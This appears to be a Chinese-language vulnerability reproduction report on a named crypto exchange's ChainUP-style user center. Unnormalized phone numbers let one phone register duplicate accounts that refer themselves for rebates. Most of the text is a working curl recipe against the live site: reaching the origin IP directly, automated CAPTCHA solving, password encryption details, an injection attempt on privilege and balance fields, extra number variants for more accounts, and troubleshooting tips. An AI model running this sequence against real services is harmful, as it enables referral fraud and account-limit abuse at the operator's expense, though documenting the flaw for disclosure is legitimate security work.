# BitXEX / ChainUP 系 /uc/p：手机号未归一化 → 同号重复建号 + 自邀返佣

## 适用面 / 原理
白标交易所的 ChainUP 系用户中心 `/uc/p` 在「用户名(手机号)是否存在」判定与注册写入两处都只做
**字面字符串**比对，不做 E.164 / 去前导 0 归一化。于是同一物理号码可以写作 `XXXXXXXXXX`
与 `0XXXXXXXXXX` 两个不同"用户名"，而短信网关按真实号码投递 —— 两个账号都收得到验证码。
注册体中的 `inviteCode` 被直接采信（不校验与注册者关系），因此第二个账号可以绑到第一个账号下面，
形成「一人多号 + 自邀返佣」。

## 前置条件
1. 可控收件手机号（自建号/测试接码；**不要用真实用户号码建号**）。
2. 能自动通过 GeeTest v4 换 `judgeToken`：`GET /uc/p/gt/init` 取 gt，完成滑块后得四元组
   `lot_number / pass_token / gen_time(10 位秒) / captcha_output`，拼成 JSON 作为 `geetest` 参数。
3. 密码加密契约：前端 bundle 内 RSA 公钥（KEY_A，1024-bit PKCS#1 v1.5）；
   明文 > 117 字节时按 117 字节分块，各自 RSA 加密，密文 hex 用逗号拼接。

## 复现（串行，judgeToken 一次性，勿复用）

### 1) 存在性 oracle 变体对照
```bash
# canonical：真实号码
curl -sS --noproxy '*' --resolve www.bitxex.cloud:443:<ORIGIN_IP> -G \
  'https://www.bitxex.cloud/uc/p/name/judge' \
  --data-urlencode 'userName=<PHONE>' \
  --data-urlencode 'countryCode=<CC>' \
  --data-urlencode 'geetest={"captcha_id":"...","lot_number":"...","pass_token":"...","gen_time":"...","captcha_output":"..."}'

# 变体：前导 0（另需一次新的滑块）
curl -sS --noproxy '*' -G 'https://www.bitxex.cloud/uc/p/name/judge' \
  --data-urlencode 'userName=0<PHONE>' \
  --data-urlencode 'countryCode=<CC>' \
  --data-urlencode 'geetest={...}'
```
判据：
```json
canonical → {"code":0,"data":{"exist":true,"judgeToken":"..."}}
variant   → {"code":0,"data":{"exist":false,"judgeToken":"..."}}
```
> 部分 ChainUP 部署路径为 `/uc/p/name/judge/register`，两种都试。

### 2) 变体发码（证明变体号码仍投递到同一台手机）
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitxex.cloud/uc/p/verify/code' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=0<PHONE>&telCountryCode=<CC>&codeType=register&judgeToken=<上一步 judgeToken>'
# → {"code":0,"msg":"success","data":true}
```
核对收件箱：canonical 账号那次注册码与本次注册码出现在**同一个**号码的收件箱里。

### 3) 变体注册（inviteCode 填自己的邀请码）
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitxex.cloud/uc/p/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=0<PHONE>&telCountryCode=<CC>&verifyCode=<SMS_CODE>&judgeToken=<judgeToken>&password=<RSA(KEY_A, pwd)>&inviteCode=<INVITE_CODE_OF_ACCOUNT_A>&registerFrom=web'
# → {"code":0,"msg":"success","data":true}
```
（示例中曾一并注入 `userType/securityLevel/kycLevel/withDrawStatus/balance/available/role/level/vipLevel/inviterId/parentId/agentId/uid/recommendCode/channelCode` 等 18 个字段，**全部被后端丢弃**，见第 5 步阴性结论。）

### 4) 登录证明是两个独立账号
```bash
curl -sS --noproxy '*' -X POST 'https://www.bitxex.cloud/uc/p/login/first' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=0<PHONE>&telCountryCode=<CC>&password=<RSA(KEY_A, pwd)>&judgeToken=<fresh>'
# → data.prefixAuth = <hex>#0<PHONE>_2   （尾部 _2 即"第 2 个账号"）

curl -sS --noproxy '*' -X POST 'https://www.bitxex.cloud/uc/p/login/second' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'prefixAuth=<prefixAuth>&phoneCode=<SMS_CODE>'
# → data.token (JWT), data.accountId=8217411, data.userName="+<CC>-0<PHONE>"
```
判据：`accountId` / JWT 内 `userId` 与账号 A 不同（本例 8217411 vs 8217409、20216370 vs 20216369）。

### 5) 权限/资金字段注入阴性（不要误报 mass assignment）
```bash
curl -sS --noproxy '*' 'https://www.bitxex.cloud/uc/u/user/infos' \
  -H 'Authorization: Bearer <账号B token>'
# → {"code":0,"data":{"id":"20216370","tel":"0<PHONE>","userType":2,"securityLevel":1,
#      "kycLevel":0,"withDrawStatus":1,"channelCode":null}}
```
注入值 `userType=1/securityLevel=9/kycLevel=3/withDrawStatus=0/balance=888888` 全部未生效。

### 6) 自邀落地
```bash
curl -sS --noproxy '*' 'https://www.bitxex.cloud/uc/u/user/invited/count' -H 'Authorization: Bearer <A token>'
# → {"code":0,"data":"1"}

curl -sS --noproxy '*' 'https://www.bitxex.cloud/uc/u/user/invited/info'  -H 'Authorization: Bearer <A token>'
# → {"code":0,"msg":"success","data":{"total":1,"items":[{"username":"31097****8603",
#      "userId":20216370,"createTime":1795015948000}]}}
```
`items[].userId` 等于账号 B 的 userId → 自邀绑定成立。继续叠加书写变体（`00<PHONE>`、`+<PHONE>`、
`<CC>-<PHONE>`、带空格/分隔符等）可进一步扩号。

## 判据汇总（三条同时成立才算）
1. 同一号码 canonical `exist=true`、变体 `exist=false`；
2. 变体的注册码落到与 canonical **同一**手机；
3. 变体账号有独立 accountId/userId，且出现在 A 的 invited/info 中。

## 失败常见原因
- `judgeToken` 一次性且 TTL 约 3–5 分钟，复用/超时 → 「Verification timeout」；
- `geetest.gen_time` 必须是 10 位秒（毫秒会 400）；
- 密码未按 117B 分块 RSA → 绑定/校验失败；
- 用 JSON 体提交表单接口 → 落到参数绑定伪象（如 48B `invalid_username`），看着像"被拦"其实是没进业务；
- 本机有系统代理/TUN 时不加 `--noproxy '*'` → 代理页或改写回包造成假阴性；直连源站最干净
  （`--resolve <host>:443:<ORIGIN_IP>`）。

## 影响与定级
按账号计的限制（注册奖励、活动资格、风控阈值、返佣拉新名额）全部可按账号数线性放大；
返佣可自产自销。不直接触达他人数据或资金，定级 medium。